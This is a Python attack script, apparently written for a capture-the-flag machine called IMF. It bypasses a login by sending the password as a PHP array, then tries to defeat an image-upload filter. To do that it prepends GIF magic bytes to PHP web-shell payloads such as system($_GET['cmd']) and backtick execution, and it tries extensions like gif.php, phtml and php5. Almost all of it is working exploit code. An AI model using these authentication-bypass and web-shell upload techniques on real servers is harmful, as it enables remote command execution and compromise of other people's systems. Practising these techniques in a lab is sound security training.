#!/usr/bin/env python3
"""IMF CTF - Upload bypass attempts"""
import requests, re, struct

s = requests.Session()
s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})

def try_upload(fname, content, ctype='image/gif'):
    if isinstance(content, str):
        content = content.encode()
    r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
        files={'file': (fname, content, ctype)})
    # Get error message
    error = ''
    if 'Error:' in r.text:
        m = re.search(r'Error:\s*(.*?)(?:<|$)', r.text)
        if m: error = m.group(1).strip()
    if 'flag' in r.text.lower():
        error = '*** FLAG FOUND ***'
    if 'success' in r.text.lower() or 'uploaded' in r.text.lower():
        # Look for upload path
        m = re.search(r'(?:uploaded|success)[^<]*', r.text, re.IGNORECASE)
        error = f"UPLOADED: {m.group(0)[:200]}" if m else "UPLOADED"
    # Check for any new content that's not the form
    m = re.search(r'</h1>\s*(.*?)(?:<form|$)', r.text, re.DOTALL)
    if m and m.group(1).strip():
        error = m.group(1).strip()[:200]
    return error, r.text

# Create a minimal valid GIF
gif_header = b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x00\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;'

# Test1: Valid GIF
err, _ = try_upload('test.gif', gif_header)
print(f"1. Valid GIF: {err}")

# Test2: GIF with PHP in comment
gif_php = gif_header + b'<?php system($_GET["cmd"]); ?>'
err, _ = try_upload('test2.gif', gif_php)
print(f"2. GIF+PHP comment: {err}")

# Test3: GIF with short PHP tags
gif_short = gif_header + b'<? system($_GET["cmd"]); ?>'
err, _ = try_upload('test3.gif', gif_short)
print(f"3. GIF+short tags: {err}")

# Test4: Without php system - just GIF
err, _ = try_upload('clean.gif', gif_header)
print(f"4. Clean GIF only: {err}")

# Test5: PNG magic
png_header = b'\x89PNG\r\n\x1a\n'
err, _ = try_upload('test.png', png_header, 'image/png')
print(f"5. PNG header: {err}")

# Test6: JPEG magic  
jpg_header = b'\xff\xd8\xff\xe0'
err, _ = try_upload('test.jpg', jpg_header, 'image/jpeg')
print(f"6. JPEG header: {err}")

# Test7: WAV file
err, _ = try_upload('test.wav', b'RIFF\x00\x00\x00\x00WAVEfmt ', 'audio/wav')
print(f"7. WAV file: {err}")

# If GIF works, try different extensions
if 'Invalid' not in str(try_upload('clean.gif', gif_header)[0]):
    for ext in ['gif', 'gif.php', 'php.gif', 'pht', 'phtml', 'php5', 'php7', 'phps']:
        err, _ = try_upload(f'shell.{ext}', gif_header)
        print(f"8. clean.{ext}: {err}")

# Test9: GIF header + PHP with different encodings
payloads = [
    ('script_tag', gif_header + b'<script language="php">system($_GET["cmd"]);</script>'),
    ('asp_tags', gif_header + b'<%system($_GET["cmd"]);%>'),
    ('base64_eval', gif_header + b'<?=`$_GET[cmd]`?>'),
    ('backtick', gif_header + b'<?=`$_GET[1]`?>'),
]
for name, payload in payloads:
    err, _ = try_upload(f'{name}.gif', payload)
    print(f"9. {name}: {err}")

# Print full response of clean GIF for analysis
err, full = try_upload('clean.gif', gif_header)
print(f"\n=== Full response for clean GIF ===\n{full}")
